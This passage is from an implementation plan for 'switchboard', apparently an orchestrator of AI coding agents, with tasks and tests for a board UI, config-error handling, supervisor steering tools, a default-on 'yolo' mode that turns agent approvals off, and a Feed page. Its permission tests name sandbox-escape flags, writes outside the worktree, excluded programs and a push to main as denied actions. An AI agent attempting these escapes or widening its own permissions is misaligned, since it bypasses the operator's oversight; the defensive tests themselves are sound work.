- **Consumes:** `cards.cards_for`, `CardOut`, `DONE_KEEP` (Task 16); `capacity_view.capacity_dicts`; `POST /api/tasks/{id}/ack` (Task 5); the stream `hello` event and `POST /api/focus` (Task 3).
- **Produces:**
  ```python
  # web/board_api.py
  class BoardColumnsOut(BaseModel):
      needs_you: list[CardOut]; working: list[CardOut]; done: list[CardOut]; idle: list[CardOut]
  class BoardCountsOut(BaseModel): needs_you: int; working: int; done: int; idle: int
  class BoardOut(BaseModel):
      columns: BoardColumnsOut; counts: BoardCountsOut; idle_shown: bool
      capacity: list[AccountCapacityOut]
  def board(core: Core, config: Config, now: datetime, *, idle: bool) -> BoardOut
      # every task that is open, or done with settled_at within DONE_KEEP, or unread; children folded (cards_for);
      # order: needs_you oldest first (waiting longest), working and done newest activity first, idle newest first;
      # idle=False leaves columns.idle empty but counts.idle real
  # board_router(core, config): GET /api/board?idle=false -> BoardOut
  ```
  ```ts
  // queries.ts (fenced)
  keys.board = (idle: boolean) => ["board", idle] as const;  export const useBoard = (idle: boolean) => ...
  // components/Board.tsx
  export function Board({ data, showIdle, onToggleIdle }: { data: BoardOut; showIdle: boolean; onToggleIdle: () => void })
      // desktop: a grid of columns, each a <section aria-label="Needs you|Working|Done|Idle"> with <h2>Name · n>;
      // phone (useIsDesktop false): the same sections stacked; "Show idle" is a toggle button (aria-pressed),
      // remembered in localStorage "sb.board.idle" (try/catch: storage may throw)
  // lib/focus.ts
  export function reportFocus(streamId: string, taskId: string | null): void   // POST /api/focus
  export function useFocusReporting(): void   // on route change (the task id of /tasks/:id, else null) and on
                                              // visibilitychange (hidden sends null); mounted once in Home's parent shell
  ```
  - Home keeps the Linear and GitHub intake rows (`<LinearIssues filter="needs_you" />`, `<GitHubIssues filter="needs_you" />`) under the Needs you column, and the Capacity strip below the board.
  - `j`/`k` move the selection across cards and `Enter` runs the selected card's primary action. The old clear, snooze and undo keys go, because those actions now sit in `⋯`.

- [ ] **Step 1: Write the failing tests.** `test_look_board.py`'s docstring lists the failure modes: a task on two columns or none; Idle shown by default or its count hidden; a read Done card staying forever; a child on its own card; the blocking item of a task that is not shown.
  ```python
  # tests/e2e/test_look_board.py (PairWorld + an M4R Deliver task, a manual draft, a helper child)
  def test_each_task_in_exactly_one_column(w, a):
      seed_one_of_each(w, a); b = w.api("GET", "/api/board?idle=true")
      ids = [c["task_id"] for col in b["columns"].values() for c in col]; assert len(ids) == len(set(ids))
      assert col_of(b, gate_task) == "needs_you" and col_of(b, coding_task) == "working"
      assert col_of(b, merged_task) == "done" and col_of(b, draft) == "idle"; w.write_artifact("look_board")
  def test_idle_hidden_but_counted(w, a):
      b = w.api("GET", "/api/board"); assert b["columns"]["idle"] == [] and b["counts"]["idle"] == 1 and b["idle_shown"] is False
  def test_read_done_leaves_after_24h_unread_stays(w, a):
      merge(w, a, t); w.api("POST", f"/api/tasks/{t}/ack"); w.tick(hours=25); assert t not in ids_of(board(w))
      merge(w, a, u); w.tick(hours=25); assert u in ids_of(board(w))           # positive control: unread stays
  def test_children_fold_under_their_parent(w, a): ...                         # reviewer child and helper child
  def test_needs_you_oldest_first(w, a): ...
  ```
  ```ts
  // Home.test.tsx
  it("shows Needs you, Working and Done; Idle only after Show idle", ...)
  it("tints only Needs you and Done cards", ...)
  it("stacks the columns as sections with counts on a phone", ...)
  it("reports focus on a task page and clears it when hidden", ...)
  // e2e/look-home.spec.ts. Ways it can fail, written first: 1. a column missing or Idle shown by default;
  // 2. a working card tinted; 3. the unread dot surviving a visit to the task; 4. focus not reported, so a
  // gate on the open task still pushes; or the push lost when the tab closes; 5. sideways scroll or axe.
  test("the board: columns, Show idle, tints and the unread dot", async ({ page, request }, info) => {
    const ids = (await seed(request, "/_test/board_world"))[info.project.name]!;
    for (const scheme of ["dark", "light"] as const) {
      await page.emulateMedia({ colorScheme: scheme }); await page.goto("/app/");
      await expect(page.getByRole("region", { name: "Idle" })).toHaveCount(0);
      await checkPage(page, `home-${scheme}`); await shoot(page, "t17-home", scheme, info.project.name);
    }
    await page.getByRole("button", { name: "Show idle" }).click();
    await expect(page.getByRole("region", { name: "Idle" })).toBeVisible();
    // open the unread done card's task, come back: its dot is gone
  });
  test("focus: no push while the gate task is open; one push when the tab closes", ...)   // the server's Telegram fake
  ```
- [ ] **Step 2: Run them to see them fail.** Expected: 404 on `/api/board`, and the old sections rendered.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/e2e/test_p2e_home.py`, `pnpm build`, `pnpm test`, `pnpm e2e:p2e` and `pnpm e2e:rp`. The p2e and rp Home screenshots change on purpose; list them in the report.
- [ ] **Step 5: Commit** `feat(web-ui): Home as a board of cards; focus reporting (Pair Task 17)`.

### Task 18: Config errors once, and a run that never got a session (operator reports, 2026-10-19)

Wave W4: needs Task 2 (`attention.py`) and Task 14 (`blockers.normalise`, the crash path with the per-(task, step) count).

Two failures the operator hit on 2026-10-19 that no earlier task covers:
- **The jo-loans validator.** `validators/jo-loans.sh` `store-copy` failed on EPERM writing the clone's `.git/info/exclude`. It came back three times as a red "Delivery failed / blockers" card, with raw paths and a SHA. The cause was the operator's config, not the candidate.
- **A build run with no session.** Run `r_5790c8ebef29` sat `running` with `session_id` NULL for about 20 h, holding an account slot. The heartbeat judges `session_gone` only once a session existed (`core/heartbeat.py:259`).

**Files:**
- Modify:
  - `switchboard/src/switchboard/workflow/validation.py`: classify environment failures;
  - `switchboard/src/switchboard/workflow/core_steps.py`: the validate step's failure path (fence `# Pair Task 18`);
  - `switchboard/src/switchboard/core/heartbeat.py`: the never-started rule;
  - `switchboard/src/switchboard/config.py`: `heartbeat.session_start_seconds` (fenced);
  - `switchboard/src/switchboard/doctor.py`: the `validation config` line (fenced);
  - `switchboard/src/switchboard/attention.py`: the kinds `config_error` (Interrupt) and `config_error.waiting` (Unread) (fenced);
  - `switchboard/src/switchboard/channels/render.py`: `ERROR_WORDS["config_error"]` (fenced);
  - `switchboard/README.md`: `heartbeat.session_start_seconds`;
  - `HOW-IT-WORKS.md` (§5b).
- Test:
  - `switchboard/tests/e2e/test_config_error_once.py`, with artifact `config_error_once.e2e.json`;
  - `switchboard/tests/test_heartbeat.py`.

**Interfaces:**
- **Consumes:** `attention.decide` (Task 2); `crash.first` / `crash.second` and `runs.failed(run, "crash", ...)` (Task 14); `blockers.normalise(text: str) -> str` (Task 14).
- **Produces:**
  ```python
  # validation.py
  def environment_failure(result: CommandResult) -> str | None
      # "permission" (EPERM/EACCES in stderr, or sandbox-exec/bwrap deny), "missing_tool" (exit 126/127),
      # "usage" (exit 64): the command could not run as configured; None for an ordinary test failure
  CONFIG_ERROR_TEXT = "The {repo} check `{name}` can't run as configured: {reason}. Fix it in the validator, then Retry."
  # render.py: ERROR_WORDS["config_error"] = "can't run as configured"
  # core_steps: a required command whose environment_failure is not None. The first occurrence raises a
  #   `failure` question, error_kind "config_error", event "config_error" (Interrupt, blocking), attention key
  #   f"config_error:{repo}:{name}:{normalise(first stderr line)}".
  #   A later delivery with the same OPEN key raises no question: its validate step waits
  #   (stage.reason = "waiting_config", quiet line "waiting on a config fix") and records a non-blocking
  #   `config_error.waiting` (Unread), keyed f"config_error:{task_id}:...". Answering Retry on the open item,
  #   or closing it, re-runs validate on every task waiting on that key.
  # heartbeat: a run `running`/`starting` with session_id None for > heartbeat.session_start_seconds (default 300)
  #   -> cause "never_started" -> runs.failed(run, "crash", "never_started"), the crash path of Task 14
  #   (counted once per (task, step); no session, so the first branch restarts quietly; the second is one interrupt)
  ```

- [ ] **Step 1: Write the failing tests.**
  ```python
  def test_validator_eperm_is_one_config_error(w):
      a = w.deliver(); w.validator_fails(a, "store-copy", stderr="...exclude: Operation not permitted", code=1)
      q = w.question(); assert q["body"]["error_kind"] == "config_error"
      assert w.telegram_texts()[-1].startswith("The platform check `store-copy` can't run as configured: ")
      assert "/Users/" not in w.telegram_texts()[-1] and "4c629d" not in w.telegram_texts()[-1]
  def test_same_config_error_on_a_second_delivery_does_not_interrupt(w):
      ...; b = w.deliver(); w.validator_fails(b, "store-copy", stderr=same, code=1)
      assert len(w.telegram_texts()) == 1 and w.task(b)["stage"]["reason"] == "waiting_config"
  def test_retry_on_the_open_item_reruns_the_waiting_task(w): ...   # answer Retry -> validate re-runs for task b
  def test_ordinary_test_failure_is_not_a_config_error(w): ...  # exit 1, assertion output -> correction as today
  def test_missing_tool_exit_127_is_a_config_error(w): ...
  # test_heartbeat.py
  def test_run_without_a_session_is_never_started_after_300s(): ...  # 299 s -> None; 301 s -> "never_started"
  def test_never_started_restarts_once_then_one_interrupt(w): ...
  ```
- [ ] **Step 2: Run them to see them fail.** `uv run pytest -q tests/e2e/test_config_error_once.py tests/test_heartbeat.py -k "config_error or never_started"`; expect failures on the missing `error_kind` and cause.
- [ ] **Step 3: Implement** the signatures above. `doctor` gains a `validation config` WARN that lists the open `config_error` keys with their plain text.
- [ ] **Step 4: Run them to pass,** plus `tests/e2e/test_m4_validation*.py tests/e2e/test_m4r*.py tests/test_heartbeat.py`.
- [ ] **Step 5: Commit** `fix(switchboard): config errors reach the operator once; a run with no session is restarted (Pair Task 18)`.

---


### Task 19: The supervisor picks the workflow and steers (design A, operator-approved 2026-10-19)

Wave W6: needs Task 13 (the chat tools), Task 10 (rounds and the gate) and Task 11 (account moves). This is design A from the 2026-10-19 conversation. Design B (Core keeps only invariants and the LLM composes workflows) is a later phase (roadmap item 031), not this task.

**Files:**
- Modify:
  - `switchboard/src/switchboard/orchestrator/tools.py`
  - `switchboard/src/switchboard/orchestrator/policy.py`
  - `switchboard/src/switchboard/orchestrator/prompt.py`
  - `switchboard/src/switchboard/workflow/pair/kind.py` (fenced: `extend_rounds`, `add_second_look`)
  - `switchboard/src/switchboard/security/probe.py` (non-user wake rows)
  - `switchboard/tests/test_m4s_wake.py` (pins)
  - `HOW-IT-WORKS.md` (§3a)
- Test:
  - `switchboard/tests/e2e/test_supervisor_steer.py`, artifact `supervisor_steer.e2e.json`
  - regenerated `m4s_tools.e2e.json` and `m4s_rule_of_two.e2e.json`

**Interfaces:**
- **Consumes** `create_pair_task` and `send_to_run` (Task 13), `admit_pair` (Task 9), `create_delivery` (existing), `create_task` (existing manual), and the Pair round state (`pair_state.round_cap`, Tasks 1, 9 and 10).
- **Produces** these tools:

  | Tool | Args | Class |
  |---|---|---|
  | `start_work` | `repo`, `brief`, `workflow: "auto"\|"pair"\|"deliver"\|"manual"\|"answer" = "auto"`, `max_rounds=None`, `second_look=False`, `account=None` | `USER_WAKE_TOOLS` |
  | `steer` | `task`, `action: "add_second_look"\|"extend_rounds"\|"move_account"\|"reprioritise"`, `value=None` | `UNGATED_TOOLS` |
  | `split` | `task`, `into: list[str]` | `USER_WAKE_TOOLS` |

  **`start_work`:**
  - It replaces `create_pair_task` in the prompt. Keep `create_pair_task` as an alias.
  - With `auto`, the brain chooses and must pass `reason` (at most 120 characters). Core records `task.workflow_choice {workflow, reason}` as a quiet event.
  - `answer` creates nothing and returns "answer in chat".

  **`steer`** (its `UNGATED_TOOLS` reason: "adds review or capacity and never publishes, pushes, starts work or sends text to an agent"):
  - `add_second_look`: one extra review round.
  - `extend_rounds`: `+2` to the phase's round cap, at most once per phase. A second call is refused.
  - `move_account`: only to an account the scheduler would pick anyway (most headroom).
  - `reprioritise`: queue order only.
  - Each action records `task.steered {action, by: "supervisor"}` (Unread).

  **`split`** creates draft tasks and starts none.

  **Free-text nudges** stay as `send_to_run`, in `USER_WAKE_TOOLS` and unchanged.
- **Prompt:** a rubric of at most 12 lines, covering:
  - code change → pair;
  - "careful" or the repo has `review.careful: true` → deliver;
  - a one-off script or a look-up → manual;
  - no code → answer;
  - extend rounds before escalating, only when the last round's open points shrank;
  - never steer to skip the plan gate or an escalation.

- [ ] **Step 1: Write the failing tests.**
  ```python
  @pytest.mark.parametrize("brief,expect", [("add a login button", "pair"), ("carefully migrate the db", "deliver"),
      ("what does run_item do?", "answer"), ("one-off: count rows in prod table x", "manual")])
  def test_auto_choice_records_reason(w, brief, expect):  # fake brain scripted to pick `expect`
      w.chat(brief); ev = w.events("task.workflow_choice")
      assert (ev[-1]["workflow"] if expect != "answer" else "answer") == expect and len(ev[-1].get("reason", "x")) <= 120
  def test_steer_allowed_in_non_user_wake(w):
      out = w.brain.call_in_wake("run_idle", "steer", {"task": t, "action": "extend_rounds"}); assert "extended to 7" in out
  def test_extend_rounds_once_per_phase(w): ...  # second call -> "already extended this phase"
  def test_split_and_send_to_run_refused_in_non_user_wake(w):
      for tool in ("split", "start_work", "send_to_run"): assert "needs the operator's message" in w.brain.call_in_wake("run_idle", tool, {...})
  def test_steer_never_skips_gate(w): ...  # no steer action changes phase plan_gate -> coding
  def test_orchestrator_still_passes_rule_of_two(w): assert role_verdict(w, "orchestrator")["violates"] is False
  ```
- [ ] **Step 2: Run them to see them fail.** `uv run pytest -q tests/e2e/test_supervisor_steer.py`. Expect unknown tool `start_work` or `steer`.
- [ ] **Step 3: Implement** the tools, the prompt rubric and the pins.
- [ ] **Step 4: Run them to pass,** plus `tests/e2e/test_pair_chat.py`, `tests/test_m4s_wake.py`, the orchestrator pins and `tests/e2e/test_m4s_rule_of_two.py` (regenerate once and read the diff: only the new rows).
- [ ] **Step 5: Commit** `feat(switchboard): the supervisor picks the workflow and steers (Pair Task 19)`.

### Task 20: YOLO everywhere (operator-approved 2026-10-19)

Wave W4: needs Task 7 (the policy's Pair branches and `PairGuardWorld`) and Task 15 (it regenerates `m4s_rule_of_two.e2e.json` first; Task 20 regenerates it next, and Task 13 after it in W5). It must land before W5.

**Files:**
- Modify:
  - `switchboard/src/switchboard/config.py` (`Settings.yolo`, `RepoConfig.yolo: bool | None`, `repo_yolo`; fence `# Pair Task 20`)
  - `switchboard/src/switchboard/core/grants.py` (`config_grants` reads `repo_yolo`; the source in the reason)
  - `switchboard/src/switchboard/runtimes/base.py` (`RunSpec.yolo`; fenced)
  - `switchboard/src/switchboard/core/runs.py` (`_spec` sets `yolo`; fenced)
  - `switchboard/src/switchboard/runtimes/policy.py` (`decide(..., yolo=False)`, the yolo deny; fenced)
  - `switchboard/src/switchboard/runtimes/claude.py` (passes `yolo=spec.yolo`; fenced)
  - `switchboard/src/switchboard/runtimes/codex.py` (`approval_for(spec)` at thread start and in `_turn_params`; fenced)
  - `switchboard/src/switchboard/security/rule_of_two.py` (Codex on a yolo repo; fenced)
  - `switchboard/src/switchboard/security/probe.py` (`_yolo` uses `repo_yolo` and covers Codex; fenced)
  - `switchboard/src/switchboard/doctor.py` (`_yolo_checks` text; fenced)
  - the test config builders that pin an ask or a non-yolo verdict set `yolo: false` (L12; fenced `# Pair Task 20`): at least `switchboard/tests/conftest.py` (`config`), `tests/test_rule_of_two.py` (`make_config`) and `tests/e2e/test_m4s_rule_of_two.py` (`make_config`), plus each E2E world config writer that the full run shows failing on an ask
  - `switchboard/tests/test_policy_yolo.py`, `tests/test_rule_of_two_yolo.py`, `tests/test_doctor_yolo.py`, `tests/test_grants.py` (pins; failure mode 6 of `test_rule_of_two_yolo.py` is reversed)
  - `switchboard/README.md` (the `yolo` settings key; the "Yolo mode" section)
  - `HOW-IT-WORKS.md` (§6, the yolo bullet)
- Test:
  - `switchboard/tests/e2e/test_yolo_everywhere.py`, artifact `yolo_everywhere.e2e.json`
  - regenerated `m4s_rule_of_two.e2e.json`

**Interfaces:**
- **Consumes:** `grants.config_grants`, `policy.decide`/`_decide`/`request_kinds`/`excluded_programs`, the Pair branch of `decide` (Task 7), `RunSpec.pair_role` (Task 1), Codex `APPROVAL` and `_turn_params`, probe `_yolo`, doctor `_yolo_checks`.
- **Produces:**
  ```python
  # config.py
  Settings.yolo: bool = True                    # switchboard.yaml; the global default (L12)
  RepoConfig.yolo: bool | None = None           # repos.yaml; None inherits Settings.yolo
  def repo_yolo(config: Config, alias: str) -> bool    # repo.yolo if not None else config.settings.yolo; KeyError unknown alias
  # core/grants.py
  def config_grants(config: Config) -> list[Grant]
      # one `yolo:<alias>` grant per repo where repo_yolo is true; reason "repos.yaml yolo: true" when the repo
      # sets it, "switchboard.yaml yolo: true (inherited)" when inherited; the revoke refusal says
      # "set yolo: false on <alias> in repos.yaml"
  # runtimes/base.py
  RunSpec.yolo: bool = False
  # core/runs.py _spec: yolo = repo_yolo(config, task.repo) and spec.pair_role is None   (L13: Pair runs ignore it)
  # runtimes/policy.py
  DENY_YOLO_OUTSIDE = "outside the worktree: denied (yolo: nobody is asked); work inside the worktree"
  DENY_YOLO_SKILL = "this skill changed since it was checked: denied (yolo: nobody is asked)"
  DENY_YOLO_UNSANDBOXED = ("this command would run outside the Bash sandbox: denied (yolo: nobody is asked);"
                           " drop the escape flag or the excluded program")
  DENY_YOLO_ASK = "denied (yolo: nobody is asked); find another way, or report the blocker in your result"
  def yolo_deny_reason(tool_name: str, tool_input: dict[str, Any], cwd: Path, *,
                       unsandboxed: frozenset[str] | None) -> str
      # Skill -> DENY_YOLO_SKILL; Bash (escape flag, excluded program, sandbox off) -> DENY_YOLO_UNSANDBOXED;
      # an edit or read tool with a path outside cwd -> DENY_YOLO_OUTSIDE; anything else -> DENY_YOLO_ASK
  decide(..., yolo: bool = False) -> Decision
      # last, after grants: yolo and the result is "ask" -> Decision("deny", yolo_deny_reason(...)).
      # Never turns a deny into anything else; AskUserQuestion is not a policy ask (L13) and stays as it is
  # runtimes/codex.py
  APPROVAL_YOLO = "never"
  def approval_for(spec: RunSpec) -> str    # APPROVAL_YOLO when spec.yolo, else APPROVAL ("on-request");
      # used in the thread/start params and in _turn_params. sandboxPolicy is unchanged; a Pair reviewer
      # (spec.yolo is False, L13) keeps Task 8's handling
  # security/probe.py
  def _yolo(world, role, runtime, alias) -> bool
      # repo_yolo(world.config, alias) or a grant covering bash; Claude and Codex; never pair_author,
      # pair_reviewer or the orchestrator
  # security/rule_of_two.py: a Codex run with yolo: RunFacts.yolo True -> "bash_unasked" in sensitive_access,
  #   no "operator_answers_asked_calls" human gate, and no "yolo:bash_unasked_unsandboxed" (approvals off means
  #   no command leaves the Codex sandbox)
  # doctor._yolo_checks: one WARN per yolo repo naming its source ("from switchboard.yaml" or "set in repos.yaml");
  #   the "still holding" text: "edits outside the worktree, a changed-skill Skill call and excluded commands are
  #   denied with a reason to the agent, never asked"; and "Codex runs with approvals off (approvalPolicy never),
  #   inside its sandbox"; fix: "set yolo: false on <alias> in repos.yaml, or yolo: false in switchboard.yaml"
  ```
- **Unchanged, and each pinned by a test row below:** the Bash sandbox, the egress allowlist and the credential scrub; Pair's push and gh guards (Task 7); the pre-push secrets scan; the plan gate; the PR; the orchestrator's closed tool list and `orchestrator/policy.py` (the chat is never yolo).

- [ ] **Step 1: Write the failing tests.** `test_yolo_everywhere.py`'s docstring lists the failure modes first: a repo that does not inherit the default, or one that cannot opt out; a remaining ask still raising an operator question; a deny with no reason for the agent; Codex still asking, or leaving its sandbox; the guards, the scan, the plan gate or the orchestrator loosened by yolo; doctor silent about an inherited yolo.
  ```python
  # tests/e2e/test_yolo_everywhere.py (M4SWorld capture; PairGuardWorld for the guard row)
  def test_repos_inherit_the_global_default(tmp_path):
      cfg = load_config(tmp_path, settings={}, repos=[{"alias": "app"}, {"alias": "lib", "yolo": False}])
      assert cfg.settings.yolo is True and repo_yolo(cfg, "app") is True and repo_yolo(cfg, "lib") is False
      assert [g.id for g in grants.config_grants(cfg)] == ["yolo:app"]
      assert "inherited" in grants.config_grants(cfg)[0].reason
  def test_global_off_and_one_repo_on(tmp_path):
      cfg = load_config(tmp_path, settings={"yolo": False}, repos=[{"alias": "app", "yolo": True}, {"alias": "lib"}])
      assert [g.id for g in grants.config_grants(cfg)] == ["yolo:app"]
  @pytest.mark.parametrize("tool,inp,reason", [
      ("Write", {"file_path": "/etc/x"}, DENY_YOLO_OUTSIDE),
      ("Bash", {"command": "docker ps"}, DENY_YOLO_UNSANDBOXED),                     # an excluded program
      ("Bash", {"command": "ls", "dangerouslyDisableSandbox": True}, DENY_YOLO_UNSANDBOXED),
      ("Skill", CHANGED_SKILL_INPUT, DENY_YOLO_SKILL)])
  def test_remaining_asks_are_denied_with_a_reason_never_asked(w, tool, inp, reason):
      r = w.can_use_tool(builder(w), tool, inp)
      assert r.behavior == "deny" and r.message == reason and w.questions() == []
  def test_in_worktree_work_runs_unasked_and_is_audited(w):
      assert w.can_use_tool(builder(w), "Bash", {"command": "uv run pytest -q"}).behavior == "allow"
      assert w.events("permission.auto_allowed")[-1]["grant_id"] == "yolo:app"
  def test_repo_with_yolo_false_still_asks(w):                       # positive control
      assert w.can_use_tool(builder(w, repo="lib"), "Write", {"file_path": "/etc/x"}).behavior == "ask"
  def test_codex_worker_runs_with_approvals_off_inside_its_sandbox(w):
      start_codex_builder(w, repo="app")
      assert w.codex_log("thread/start")[-1]["params"]["approvalPolicy"] == "never"
      p = w.codex_log("turn/start")[-1]["params"]
      assert p["approvalPolicy"] == "never" and p["sandboxPolicy"]["type"] == "workspaceWrite"
      assert p["sandboxPolicy"]["networkAccess"] is False
      start_codex_builder(w, repo="lib"); assert w.codex_log("turn/start")[-1]["params"]["approvalPolicy"] == "on-request"
      w.write_artifact("yolo_everywhere")
  def test_what_yolo_never_changes(w, guard_world):
      assert claude_facts(w.claude_client(builder(w)).options)["sandbox"]["enabled"] is True
      assert guard_world.can_use_tool(author(guard_world), "Bash", {"command": "git push origin main"}).behavior == "deny"
      assert guard_world.run_spec(author(guard_world)).yolo is False                     # Pair runs ignore yolo (L13)
      assert set(TOOL_NAMES) == USER_WAKE_TOOLS | set(UNGATED_TOOLS)                   # orchestrator: the closed list, unchanged
      assert "yolo" not in inspect.getsource(orchestrator_policy)
  def test_ask_user_question_is_unchanged(w):                         # L13: a decision, not a policy ask
      assert w.can_use_tool(builder(w), "AskUserQuestion", {"questions": [Q]}).behavior == "allow"
  # tests/test_rule_of_two_yolo.py (mode 6 reversed)
  async def test_codex_run_of_a_yolo_repo_is_yolo_without_an_unsandboxed_leg(tmp_path):
      v = await one(yolo_config(tmp_path), tmp_path, "builder", runtime="codex")
      assert v.facts.yolo is True and "bash_unasked" in v.legs.sensitive_access
      assert "yolo:bash_unasked_unsandboxed" not in v.legs.external
      assert "operator_answers_asked_calls" not in v.legs.human_gate
  async def test_pair_roles_and_orchestrator_are_never_yolo(tmp_path): ...
  # tests/test_doctor_yolo.py
  def test_inherited_yolo_line_names_its_source(config): assert "from switchboard.yaml" in by_name(checks, "yolo app").detail
  def test_yolo_line_says_denied_never_asked_and_codex_never(config): ...
  ```
- [ ] **Step 2: Run them to see them fail.** Run `uv run pytest -q tests/e2e/test_yolo_everywhere.py tests/test_rule_of_two_yolo.py tests/test_doctor_yolo.py`. Expected: `AttributeError: 'Settings' object has no attribute 'yolo'`, `ask` instead of `deny`, and `"on-request"`.
- [ ] **Step 3: Implement** the signatures above. In each test config builder that the full run shows failing on an ask, set `yolo: false`, and list every builder in the report.
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/test_policy.py tests/test_policy_yolo.py tests/test_grants.py tests/e2e/test_yolo_grants.py tests/e2e/test_repolish_presets.py tests/e2e/test_m4s_tools.py tests/e2e/test_chat_approvals.py tests/e2e/test_pair_guards.py tests/e2e/test_pair_profiles.py`. Then run `tests/e2e/test_m4s_rule_of_two.py` with `SWITCHBOARD_UPDATE_ARTIFACTS=1` once and read the diff: only the yolo rows may change.
- [ ] **Step 5: Commit** `feat(switchboard): yolo everywhere: on by default, Codex approvals off, remaining asks denied (Pair Task 20)`.

### Task 21: UI: the Feed

Wave W6: needs Task 16 (the card's dot and preview rules, the browser world), Task 5 (`ack`), Task 3 (`sent_at`, the attention items the callers record) and Task 9 (Pair rounds as entries).

**Files:**
- Create:
  - `switchboard/src/switchboard/web/feed_api.py`
  - `switchboard/web-ui/src/pages/Feed.tsx`
  - `switchboard/web-ui/src/components/FeedThread.tsx`
  - `switchboard/web-ui/e2e/look-feed.spec.ts`
- Modify:
  - `switchboard/src/switchboard/web/api.py` (mount `feed_router`, fenced)
  - `switchboard/web-ui/src/App.tsx` (route `/feed`, fenced)
  - `switchboard/web-ui/src/api/queries.ts` (fenced)
  - `switchboard/web-ui/src/live/LiveEvents.tsx` (`keysFor` adds `keys.feed`; fenced)
  - `switchboard/web-ui/src/styles.css` (fenced)
  - `switchboard/tests/e2e/pair_server.py` (`/_test/feed_world`, fenced)
  - `HOW-IT-WORKS.md` (§11 "The dashboard")
- Test:
  - `switchboard/tests/e2e/test_look_feed.py`, artifact `look_feed.e2e.json`
  - `switchboard/web-ui/src/pages/Feed.test.tsx`
  - `switchboard/web-ui/e2e/look-feed.spec.ts`, screenshots `e2e/screens/look-t21-*.png`

**Interfaces:**
- **Consumes:** `attention_items` rows (Tasks 2 to 5; decisions `interrupt` and `unread`), `task.worktree` events, `cards.preview_text` and `Dot` (Task 16), `attention_store.unread_tasks` and `POST /api/tasks/{id}/ack` (Tasks 2, 5).
- **Produces** (L3):
  ```python
  # web/feed_api.py
  WAITING_DELAY = timedelta(seconds=60)
  ENTRIES_PER_THREAD = 5
  FeedKind = Literal["turn_finished", "waiting", "worktree_created", "pr_opened", "pr_merged"]
  FEED_KINDS: dict[str, FeedKind] = {
      "run.turn_finished": "turn_finished", "pair.round": "turn_finished",
      "pair.plan_ready": "waiting", "deliver.plan_approval": "waiting", "plan_mode.ready": "waiting",
      "permission.asked": "waiting", "decision.asked": "waiting", "pair.escalation": "waiting",
      "agent.escalate": "waiting", "routine.escalated": "waiting", "budget.cap": "waiting",
      "gate.grant": "waiting", "gate.helper_proposal": "waiting", "gate.linear_held": "waiting",
      "pr.ready": "pr_opened", "review.ready": "pr_opened", "pr.merged": "pr_merged"}
      # plus the `task.worktree` event -> "worktree_created"; any other kind is not a feed entry
  def entry_kind(event_kind: str) -> FeedKind | None
  class FeedEntryOut(BaseModel): id: str; kind: FeedKind; at: str; text: str; preview: str
      # text: Core's plain sentence ("Author finished its turn", "Waiting for you: Plan ready",
      #   "Worktree created on sb/t_x-add-login", "PR #12 opened", "PR #12 merged");
      # preview: preview_text of the run's newest run.message at or before `at` ("" when none)
  class FeedThreadOut(BaseModel):
      task_id: str; title: str; repo: str; branch: str | None; dot: Dot
      running: bool; unread: bool; last_at: str; more: int; entries: list[FeedEntryOut]   # newest first, at most 5
  class FeedOut(BaseModel):
      pinned: list[FeedThreadOut]; threads: list[FeedThreadOut]; unread: int; next_before: str | None
  def feed(core: Core, config: Config, now: datetime, *, before: datetime | None, limit: int) -> FeedOut
      # a "waiting" entry is shown only while its item is open and created_at <= now - WAITING_DELAY (an item
      #   answered sooner never appears); threads with a live run are `pinned`, whatever their age; the rest
      #   newest last_at first, paged by `before`; unread = threads whose task is in unread_tasks
  # feed_router(core, config):
  GET /api/feed?before=<iso>&limit=30 -> FeedOut        # limit 1..100
  GET /api/feed/unread -> {"unread": int}                # the nav badge (Task 25)
  ```
  ```ts
  // queries.ts (fenced)
  keys.feed = ["feed"] as const;  export const useFeed = () => ...;  export const useFeedUnread = () => ...
  // FeedThread.tsx: <FeedThread thread onOpen /> is a disclosure; opening it calls POST /api/tasks/{id}/ack
  //   (the attention gate's acknowledgement) and invalidates keys.feed, the ["board"] prefix and keys.card(id);
  //   the entry text and preview are text nodes
  // Feed.tsx at /feed: <h1>Feed</h1>, a "Running" group (pinned), then the stream, "Older" pages by next_before
  ```

- [ ] **Step 1: Write the failing tests.** `test_look_feed.py`'s docstring lists the failure modes first: a waiting entry shown at once, or never; an answered question still listed as waiting; a running thread scrolled out of sight; an opened thread still unread on Home; agent text rendered as markup; entries of two tasks mixed in one thread.
  ```python
  # tests/e2e/test_look_feed.py (PairWorld; an M4R Deliver task for worktree and turn entries)
  def test_entries_by_kind_threaded_by_task(w, a):
      t = run_pair_to_merge(w, a); kinds = [e["kind"] for e in thread(w, t)["entries"]]
      assert {"worktree_created", "turn_finished", "pr_opened", "pr_merged"} <= set(kinds)
      assert all(e_task(w, e) == t for e in thread(w, t)["entries"]); w.write_artifact("look_feed")
  def test_waiting_shows_only_after_the_delay(w, a):
      reach_gate(w, a, t); w.tick(seconds=59); assert "waiting" not in kinds_of(w, t)
      w.tick(seconds=2); assert "waiting" in kinds_of(w, t)
  def test_answered_in_time_is_never_waiting(w, a):
      reach_gate(w, a, t); w.tick(seconds=30); w.tap("Approve"); w.tick(seconds=60); assert "waiting" not in kinds_of(w, t)
  def test_running_threads_are_pinned(w, a):
      old = start_long_run(w); w.tick(hours=3); make_noise_elsewhere(w, n=40)
      f = w.api("GET", "/api/feed?limit=5"); assert old in [p["task_id"] for p in f["pinned"]]
  def test_opening_a_thread_acknowledges_through_the_gate(w, a):
      peer_round(w, a, t); assert w.api("GET", "/api/feed/unread")["unread"] == 1
      w.api("POST", f"/api/tasks/{t}/ack")
      assert w.api("GET", "/api/feed/unread")["unread"] == 0 and t not in attention_store.unread_tasks(w.core)
  def test_preview_is_plain_text(w, a): ...   # the hostile message -> its cleaned first two lines
  ```
  ```ts
  // Feed.test.tsx
  it("pins running threads above the stream", ...)
  it("opening a thread posts ack and clears its unread mark", ...)
  it("renders entry previews as text", ...)
  // e2e/look-feed.spec.ts. Ways it can fail, written first: 1. a running thread not at the top; 2. an
  // opened thread still unread on Home or in the badge; 3. agent text as HTML; 4. sideways scroll or axe.
  test("the feed: pinned running threads; opening a thread acknowledges it", async ({ page, request }, info) => {
    const ids = (await seed(request, "/_test/feed_world"))[info.project.name]!;
    for (const scheme of ["dark", "light"] as const) {
      await page.emulateMedia({ colorScheme: scheme }); await page.goto("/app/feed");
      await expect(page.getByRole("region", { name: "Running" }).getByText(ids.runningTitle)).toBeVisible();
